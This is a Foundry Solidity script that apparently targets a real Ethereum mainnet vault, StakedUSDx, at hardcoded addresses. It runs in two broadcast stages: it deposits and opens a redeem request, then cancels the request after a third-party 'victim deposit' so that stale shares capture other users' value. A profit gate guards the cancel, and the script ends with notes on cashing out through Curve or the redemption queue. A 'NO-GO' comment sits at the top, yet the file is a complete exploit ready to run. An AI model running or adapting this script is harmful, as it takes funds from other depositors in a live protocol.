// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {Script} from "forge-std/Script.sol";

interface IERC20Axis {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IStakedUSDxAxis is IERC20Axis {
    function asset() external view returns (address);
    function deposit(uint256 assets, address receiver) external returns (uint256 shares);
    function requestRedeem(uint256 shares, address controller, address owner) external returns (uint256 requestId);
    function cancelRedeemRequest(uint256 requestId, address controller) external returns (uint256 sharesReturned);
    function convertToAssets(uint256 shares) external view returns (uint256);
    function depositPaused() external view returns (bool);
    function previewDeposit(uint256 assets) external view returns (uint256 shares);
    function redemptionState(uint256 requestId, address controller)
        external
        view
        returns (
            uint256 requestId_,
            address controller_,
            address owner_,
            uint256 shares,
            uint256 assetsReserved,
            uint256 requestedAt,
            uint256 eligibleAt,
            bytes32 policyId,
            uint8 status
        );
}

interface IUsdxTokenAxis {
    function paused() external view returns (bool);
}

/// @notice Guarded two-stage driver for the conditional StakedUSDx stale-share cancellation bug.
/// @dev VERDICT FOR THIS CAMPAIGN: NO-GO. Do not broadcast without an observed third-party
///      deposit during the pending request window and explicit override environment gates.
///      Reads PRIVATE_KEY, MODE, ATTACK_USDX/REQUEST_ID, MIN_PROFIT_USDX from env only.
contract AxisStaleShareAttack is Script {
    address constant USDX = 0xa1fA7777974312f7d801A8880714a218F76233f8;
    address constant VAULT = 0xEB892628D1E58BC475A6dCB7F5dBC4F591632AA4;

    event log_named_uint(string key, uint256 value);
    event log_named_string(string key, string value);

    function run() external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        string memory mode = vm.envOr("MODE", string("open"));

        require(block.chainid == 1, "ABORT: wrong chain id (expected 1)");
        require(IStakedUSDxAxis(VAULT).asset() == USDX, "ABORT: vault asset changed");
        require(!IStakedUSDxAxis(VAULT).depositPaused(), "ABORT: vault deposits paused");
        require(!IUsdxTokenAxis(USDX).paused(), "ABORT: USDx paused");

        if (keccak256(bytes(mode)) == keccak256(bytes("open"))) {
            // Stage 1: deposit USDx and open an async redeem request.
            uint256 amount = vm.envUint("ATTACK_USDX");
            require(amount > 0, "ABORT: ATTACK_USDX must be >0");
            require(IERC20Axis(USDX).balanceOf(attacker) >= amount, "ABORT: attacker USDx balance too low");
            require(IStakedUSDxAxis(VAULT).previewDeposit(amount) > 0, "ABORT: zero shares");

            vm.startBroadcast(pk);
            IERC20Axis(USDX).approve(VAULT, amount);
            uint256 shares = IStakedUSDxAxis(VAULT).deposit(amount, attacker);
            uint256 requestId =
                IStakedUSDxAxis(VAULT).requestRedeem(shares, attacker, attacker);
            vm.stopBroadcast();

            emit log_named_uint("shares_minted_and_pending", shares);
            emit log_named_uint("request_id", requestId);
            emit log_named_uint("assets_reserved_wei", amount);
            emit log_named_string("next_step", "Wait for a third-party deposit while PENDING, then run MODE=cancel with REQUEST_ID; abort if none.");
        } else if (keccak256(bytes(mode)) == keccak256(bytes("cancel"))) {
            // Stage 2: cancel after a third-party deposit has occurred; guarded by MIN_PROFIT_USDX.
            uint256 requestId = vm.envUint("REQUEST_ID");
            uint256 minProfit = vm.envOr("MIN_PROFIT_USDX", uint256(0));
            (
                ,
                address controller,
                address owner,
                uint256 shares,
                uint256 assetsReserved,
                ,
                ,
                ,
                uint8 status
            ) = IStakedUSDxAxis(VAULT).redemptionState(requestId, attacker);
            require(controller == attacker || owner == attacker, "ABORT: request not controlled by attacker");
            require(status == 1, "ABORT: request is not PENDING");
            require(shares > 0 && assetsReserved > 0, "ABORT: empty request");

            uint256 currentValue = IStakedUSDxAxis(VAULT).convertToAssets(shares);
            require(currentValue >= assetsReserved + minProfit, "ABORT: minProfit not met (victim deposit missing)");

            vm.startBroadcast(pk);
            uint256 returned = IStakedUSDxAxis(VAULT).cancelRedeemRequest(requestId, attacker);
            vm.stopBroadcast();

            uint256 finalValue = IStakedUSDxAxis(VAULT).convertToAssets(returned);
            emit log_named_uint("shares_returned", returned);
            emit log_named_uint("assets_reserved", assetsReserved);
            emit log_named_uint("value_before_cancel", currentValue);
            emit log_named_uint("value_after_cancel", finalValue);
            emit log_named_uint("unrealized_gain_wei", finalValue > assetsReserved ? finalValue - assetsReserved : 0);
            emit log_named_string("exit_note", "sUSDx can exit via Curve sUSDx/USDx instantly for small size, or via requestRedeem + 7d cooldown + REDEMPTION_SERVICER Safe service for large size.");
        } else {
            revert("ABORT: MODE must be open or cancel");
        }
    }
}
